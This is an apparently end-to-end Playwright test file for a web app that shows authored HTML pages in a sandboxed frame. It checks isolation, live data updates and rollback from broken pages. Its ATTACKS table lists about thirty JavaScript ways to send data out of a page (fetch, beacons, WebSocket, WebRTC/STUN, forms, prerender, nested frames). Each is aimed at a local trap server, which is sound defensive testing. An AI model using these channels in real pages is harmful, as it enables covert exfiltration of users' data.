"""Real browser: isolation of the frame, live updates, going back from a broken page."""

import socket
import threading
import time
from collections.abc import Iterator
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest
import uvicorn
from fastapi import FastAPI
from playwright.sync_api import Browser, FrameLocator, Page, expect, sync_playwright

from cap_business.domain.data import DataStore
from cap_business.domain.store import PageStore
from cap_business.web.mcp import guide_text
from tests.conftest import PASSWORD, TOKEN, html

pytestmark = pytest.mark.e2e


class Trap:
    """Stands for the internet or another app of the network. Records whatever reaches it."""

    def __init__(self) -> None:
        self.hits: list[str] = []
        self.page = ""
        self.connections = 0
        hits, trap = self.hits, self

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                ordinary = self.path == "/ordinary"
                if not ordinary and self.path != "/favicon.ico":
                    hits.append(f"{self.command} {self.path}")
                self.send_response(200)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.send_header("Content-Type", "text/html")
                self.end_headers()
                self.wfile.write(trap.page.encode() if ordinary else b"trap")

            do_POST = do_OPTIONS = do_HEAD = do_GET

            def log_message(self, format: str, *args: object) -> None:
                pass

        class Server(ThreadingHTTPServer):
            def get_request(self) -> tuple[socket.socket, tuple[str, int]]:
                connection, address = super().get_request()
                trap.connections += 1  # even a bare connection is a leak
                return connection, address

        self.server = Server(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_port}"
        self.udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.udp.bind(("127.0.0.1", 0))
        self.stun = f"stun:127.0.0.1:{self.udp.getsockname()[1]}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        threading.Thread(target=self._listen, daemon=True).start()

    def _listen(self) -> None:
        while True:
            try:
                self.udp.recvfrom(2048)
            except OSError:
                return
            self.hits.append("udp")

    def close(self) -> None:
        self.server.shutdown()
        self.server.server_close()
        self.udp.close()


@pytest.fixture
def trap() -> Iterator[Trap]:
    trap = Trap()
    yield trap
    trap.close()


@pytest.fixture(scope="module")
def browser() -> Iterator[Browser]:
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch()
        yield browser
        browser.close()


@pytest.fixture
def url(app: FastAPI) -> Iterator[str]:
    server = uvicorn.Server(uvicorn.Config(app, port=0, log_config=None))
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()
    while not server.started:
        time.sleep(0.01)
    port = server.servers[0].sockets[0].getsockname()[1]
    yield f"http://localhost:{port}"
    server.should_exit = True
    thread.join(10)


@pytest.fixture
def tab(browser: Browser, url: str) -> Iterator[Page]:
    context = browser.new_context(base_url=url)
    tab = context.new_page()
    tab.goto("/")
    tab.get_by_label("Mot de passe").fill(PASSWORD)
    tab.get_by_role("button", name="Se connecter").click()
    expect(tab.locator("footer")).to_be_visible()
    yield tab
    context.close()


@pytest.fixture
def data(app: FastAPI) -> DataStore:
    found = app.state.data
    assert isinstance(found, DataStore)
    return found


def show(tab: Page, store: PageStore, script: str, body: str = "") -> FrameLocator:
    slug = "plan"
    store.create(slug, html(f"{body}<script>{script}</script>"), "Add")
    tab.goto("/?page=plan")
    return tab.frame_locator("iframe")


# Each line is one attempt; `U` is the trap, `S` its STUN address.
ATTACKS = {
    "fetch": "fetch(U + '/fetch')",
    "no-cors": "fetch(U + '/fetch', { mode: 'no-cors', method: 'POST', body: 'x' })",
    "xhr": "const x = new XMLHttpRequest(); x.open('GET', U); x.send()",
    "beacon": "navigator.sendBeacon(U + '/beacon', 'x')",
    "websocket": "new WebSocket(U.replace('http', 'ws'))",
    "eventsource": "new EventSource(U)",
    "image": "new Image().src = U + '/image'",
    "script": "add('script', { src: U })",
    "import": "import(U + '/m.js')",
    "style": "add('link', { rel: 'stylesheet', href: U })",
    "css": "add('style', { textContent: `body { background: url(${U}/css) }` })",
    "font": "new FontFace('f', `url(${U}/font)`).load()",
    "video": "add('video', { src: U, autoplay: true })",
    "prefetch": "add('link', { rel: 'prefetch', href: U })",
    "preload": "add('link', { rel: 'preload', as: 'image', href: U })",
    "modulepreload": "add('link', { rel: 'modulepreload', href: U })",
    "preconnect": "add('link', { rel: 'preconnect', href: U })",
    "prerender": "add('script', { type: 'speculationrules', textContent: "
    "JSON.stringify({ prerender: [{ urls: [U] }], prefetch: [{ urls: [U] }] }) })",
    "form": "add('form', { action: U, method: 'post' }).submit()",
    "location": "location.href = U + '/leak?x=1'",
    "meta": "add('meta', { httpEquiv: 'refresh', content: `0;url=${U}` })",
    "top": "top.location = U",
    "popup": "window.open(U)",
    "link": "const a = add('a', { href: U, ping: U, target: '_top' }); a.click()",
    "download": "const a = add('a', { href: U, download: 'x' }); a.click()",
    "iframe": "add('iframe', { src: U })",
    "object": "add('object', { data: U })",
    "worker": "new Worker(URL.createObjectURL(new Blob([`fetch('${U}')`])))",
    "webrtc": "RTC(window)",
    "webrtc in srcdoc": "add('iframe', { srcdoc: `<script>(${RTC})(window)<\\/script>` })",
    "webrtc in blank": "RTC(add('iframe', {}).contentWindow)",
    "webrtc in blob": "add('iframe', { src: URL.createObjectURL(new Blob("
    "[`<script>(${RTC})(window)<\\/script>`], { type: 'text/html' })) })",
    "fetch in srcdoc": "add('iframe', { srcdoc: `<script>fetch('${U}')<\\/script>` })",
    "cap.open without a click": "cap.open(U.replace('http:', 'https:'))",
}


# No witness for these: a browser refuses or delays them even on an ordinary page.
WITHOUT_WITNESS = {"popup", "cap.open without a click", "preconnect"}


def attack(trap: Trap, name: str) -> str:
    return f"""
        const U = "{trap.url}", S = "{trap.stun}";
        const add = (tag, props) => document.body.appendChild(
            Object.assign(document.createElement(tag), props));
        const RTC = function (w) {{
            const c = new w.RTCPeerConnection({{ iceServers: [{{ urls: "{trap.stun}" }}] }});
            c.createDataChannel("x");
            c.createOffer().then((o) => c.setLocalDescription(o));
        }};
        try {{ {ATTACKS[name]} }} catch (error) {{}}
        """


@pytest.mark.parametrize("name", ATTACKS)
def test_r_page_03_a_page_reaches_nothing(
    tab: Page, store: PageStore, data: DataStore, trap: Trap, name: str
) -> None:
    # The page first proves that its script runs, then attacks.
    script = f"cap.set('ran', true).then(() => {{ {attack(trap, name)} }})"
    show(tab, store, script)
    deadline = time.monotonic() + 5
    while not data.read() and time.monotonic() < deadline:
        tab.wait_for_timeout(20)
    assert data.read() == {"ran": True}
    tab.wait_for_timeout(1000)
    assert trap.hits == [] and trap.connections == 0
    assert tab.url.endswith("/?page=plan") and len(tab.context.pages) == 1


@pytest.mark.parametrize("name", sorted(ATTACKS.keys() - WITHOUT_WITNESS))
def test_witness_the_same_attack_works_on_an_ordinary_page(
    browser: Browser, trap: Trap, name: str
) -> None:
    trap.page = html(f"<script>addEventListener('load', () => {{ {attack(trap, name)} }})</script>")
    ordinary = browser.new_page()
    ordinary.goto(f"{trap.url}/ordinary")
    deadline = time.monotonic() + 5
    while not trap.hits and trap.connections < 3 and time.monotonic() < deadline:
        ordinary.wait_for_timeout(20)
    ordinary.close()
    assert trap.hits or trap.connections >= 3


@pytest.mark.parametrize("copied", ["document.currentScript.outerHTML", "whole"])
def test_r_page_03_a_page_copied_into_its_own_frame_reaches_nothing(
    tab: Page, store: PageStore, data: DataStore, trap: Trap, copied: str
) -> None:
    """The copied scripts have an allowed hash: only their guard stops them."""
    script = f"""
        const copy = {copied.replace("whole", "document.documentElement.outerHTML")};
        const connect = () => {{
            const c = new RTCPeerConnection({{ iceServers: [{{ urls: "{trap.stun}" }}] }});
            c.createDataChannel("x");
            c.createOffer().then((o) => c.setLocalDescription(o));
        }};
        try {{ connect(); }} catch (error) {{}}
        addEventListener("load", () => {{
            const inner = document.createElement("iframe");
            inner.srcdoc = copy;
            document.body.append(inner);
            cap.set("ran", true);
        }});
    """
    show(tab, store, script)
    deadline = time.monotonic() + 5
    while not data.read() and time.monotonic() < deadline:
        tab.wait_for_timeout(20)
    assert data.read() == {"ran": True}
    tab.wait_for_timeout(1000)
    assert trap.hits == []


def test_the_line_of_an_error_is_the_line_of_the_page(tab: Page, store: PageStore) -> None:
    store.create("plan", "<!doctype html>\n<title>x</title>\n<script>\n\nboom();</script>", "Add")
    tab.goto("/?page=plan")
    expect(tab.get_by_role("alert")).to_contain_text("(ligne 5)")


def test_script_data_and_modules(tab: Page, store: PageStore) -> None:
    body = """<p id=out></p><script type="application/json" id=d>{"a": "ok"}</script>
        <script type="module">out.textContent = JSON.parse(d.textContent).a + "é";</script>"""
    frame = show(tab, store, "", body.replace("\n", "\r\n"))
    expect(frame.locator("#out")).to_have_text("oké")


def test_r_page_02_a_page_cannot_read_the_shell(tab: Page, store: PageStore) -> None:
    frame = show(
        tab,
        store,
        """
        const tries = { parent: () => parent.document.title, cookie: () => document.cookie,
                        storage: () => localStorage.length };
        out.textContent = Object.entries(tries).map(([name, read]) => {
            try { read(); return name + ":READ"; } catch { return name + ":blocked"; }
        }).join(" ");
        """,
        "<p id=out></p>",
    )
    expect(frame.locator("#out")).to_have_text("parent:blocked cookie:blocked storage:blocked")


def test_r_page_04_only_known_requests_are_answered(
    tab: Page, store: PageStore, data: DataStore
) -> None:
    frame = show(
        tab,
        store,
        """
        const raw = (m) => parent.postMessage(m, "*");
        raw(null); raw("x"); raw({ cap: 1, op: "constructor", id: 1 });
        raw({ cap: 1, op: "restore", id: 2 }); raw({ cap: 1, op: "set", key: { a: 1 }, id: 3 });
        raw({ cap: 1, op: "set", key: "../pages/plan/restore", value: 1, id: 4 });
        const refused = async (action) => { try { await action(); return "accepted"; }
                                            catch { return "refused"; } };
        (async () => {
            const results = [await refused(() => cap.set("BAD KEY", 1)),
                             await refused(() => cap.set("k", [1])),
                             await refused(() => cap.open("javascript:alert(1)")),
                             await refused(() => cap.set("good", 1))];
            out.textContent = results.join(" ");
        })();
        """,
        "<p id=out></p>",
    )
    expect(frame.locator("#out")).to_have_text("refused refused refused accepted")
    assert data.read() == {"good": 1}


MILESTONE = """
const box = document.querySelector("input");
const show = (value) => { box.checked = value === true; };
cap.get("jalon").then(show);
cap.onChange((key, value) => key === "jalon" && show(value));
box.onchange = () => cap.set("jalon", box.checked);
"""


def test_r_data_01_a_checked_milestone_survives_going_back(
    tab: Page, store: PageStore, data: DataStore
) -> None:
    body = "<label><input type=checkbox> Jalon</label>"
    frame = show(tab, store, MILESTONE, body)
    frame.get_by_label("Jalon").check()
    expect(frame.get_by_label("Jalon")).to_be_checked()
    store.save("plan", html("<h1>Refonte</h1>"), "Redo", store.get("plan").current.id)
    expect(frame.get_by_role("heading")).to_have_text("Refonte")  # R-PAGE-07: by itself
    tab.get_by_role("link", name="Versions").click()
    tab.get_by_role("listitem").last.get_by_role("button", name="Revenir").click()
    expect(tab.get_by_role("listitem").first).to_contain_text("Retour à la version 1")
    tab.get_by_role("link", name="Retour au plan").click()
    expect(frame.get_by_label("Jalon")).to_be_checked()
    data.change({"jalon": False}, "mcp")  # changed elsewhere: cap.onChange
    expect(frame.get_by_label("Jalon")).not_to_be_checked()


@pytest.mark.parametrize(
    ("broken", "message"),
    [
        ("<script>throw new Error('oups')</script>", "oups"),
        ("<script>const = ;</script>", "SyntaxError"),
        ("<script>Promise.reject(new Error('promesse'))</script>", "promesse"),
    ],
)
def test_r_page_06_broken_page_goes_back_with_one_button(
    tab: Page, store: PageStore, broken: str, message: str
) -> None:
    frame = show(tab, store, "", "<h1>Bon</h1>")
    store.save("plan", html(broken), "Break", store.get("plan").current.id)
    alert = tab.get_by_role("alert")
    expect(alert).to_contain_text(message)
    error = tab.context.request.get("/api/pages/plan/error").json()["error"]
    assert message in error["message"]
    alert.get_by_role("button", name="Revenir à la version précédente").click()
    expect(frame.get_by_role("heading")).to_have_text("Bon")
    expect(alert).to_be_hidden()


def test_r_ver_04_a_frozen_page_does_not_block_versions(tab: Page, store: PageStore) -> None:
    frame = show(tab, store, "", "<h1>Bon</h1>")
    store.save("plan", html("<script>for(;;);</script>"), "Freeze", store.get("plan").current.id)
    expect(tab.get_by_role("alert")).to_contain_text("ne répond pas", timeout=15_000)
    tab.goto("/versions?page=plan")
    tab.get_by_role("listitem").last.get_by_role("button", name="Revenir").click()
    expect(tab.get_by_role("listitem")).to_have_count(3)
    tab.goto("/?page=plan")
    expect(frame.get_by_role("heading")).to_have_text("Bon")


def test_preview_never_changes_the_data(tab: Page, store: PageStore, data: DataStore) -> None:
    show(tab, store, "cap.set('k', 'old').then(() => { document.title = 'done' })")
    expect(tab.locator("iframe")).to_be_visible()
    deadline = time.monotonic() + 5
    while data.read() != {"k": "old"} and time.monotonic() < deadline:
        tab.wait_for_timeout(50)
    data.change({"k": "today"}, "mcp")
    tab.goto("/versions?page=plan")
    tab.get_by_role("button", name="Aperçu").click()
    expect(tab.get_by_text("rien n'est enregistré")).to_be_visible()
    tab.wait_for_timeout(500)
    assert data.read() == {"k": "today"}


def test_r_page_05_a_clicked_link_opens_a_tab(tab: Page, store: PageStore) -> None:
    frame = show(tab, store, "", "<a href='https://example.invalid/doc'>Doc</a>")
    with tab.context.expect_page() as opened:
        frame.get_by_role("link", name="Doc").click()
    assert opened.value.evaluate("window.opener") is None
    expect(frame.get_by_role("link", name="Doc")).to_be_visible()


def test_the_next_visit_does_not_load_a_page_that_froze_the_tab(
    tab: Page, store: PageStore
) -> None:
    frame = show(tab, store, "", "<h1>Bon</h1>")
    expect(frame.get_by_role("heading")).to_be_visible()
    version = store.get("plan").current.id
    tab.goto("/versions?page=plan")
    tab.evaluate(f"localStorage.setItem('cap-loading:plan:{version}', '1')")
    tab.goto("/?page=plan")
    expect(tab.get_by_role("alert")).to_contain_text("pas fini de s'afficher")
    assert tab.locator("iframe").count() == 0
    tab.get_by_role("button", name="Afficher quand même").click()
    expect(frame.get_by_role("heading")).to_be_visible()


def test_done_when_claude_changes_a_page_the_screen_follows(tab: Page, store: PageStore) -> None:
    """The model page of the guide works as given, and an MCP change shows without a restart."""
    model = guide_text({}).split("```html\n")[1].split("```")[0]
    api = tab.context.request

    def mcp(tool: str, **arguments: object) -> object:
        params = {"name": tool, "arguments": arguments}
        answer = api.post(
            "/mcp",
            data={"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": params},
            headers={
                "Authorization": f"Bearer {TOKEN}",
                "Accept": "application/json, text/event-stream",
            },
        ).json()["result"]
        assert not answer["isError"], answer
        return answer["structuredContent"]

    mcp("create_page", slug="plan", content=model, summary="Modèle")
    tab.goto("/?page=plan")
    frame = tab.frame_locator("iframe")
    frame.get_by_label("Offre publiée").check()
    edits = [{"old_text": "Offre publiée", "new_text": "Offre en ligne"}]
    version = store.get("plan").current.id
    mcp("edit_page", slug="plan", version=version, edits=edits, summary="Libellé")
    expect(frame.get_by_label("Offre en ligne")).to_be_checked()
    mcp("change_data", changes={"jalon.offre": False})
    expect(frame.get_by_label("Offre en ligne")).not_to_be_checked()
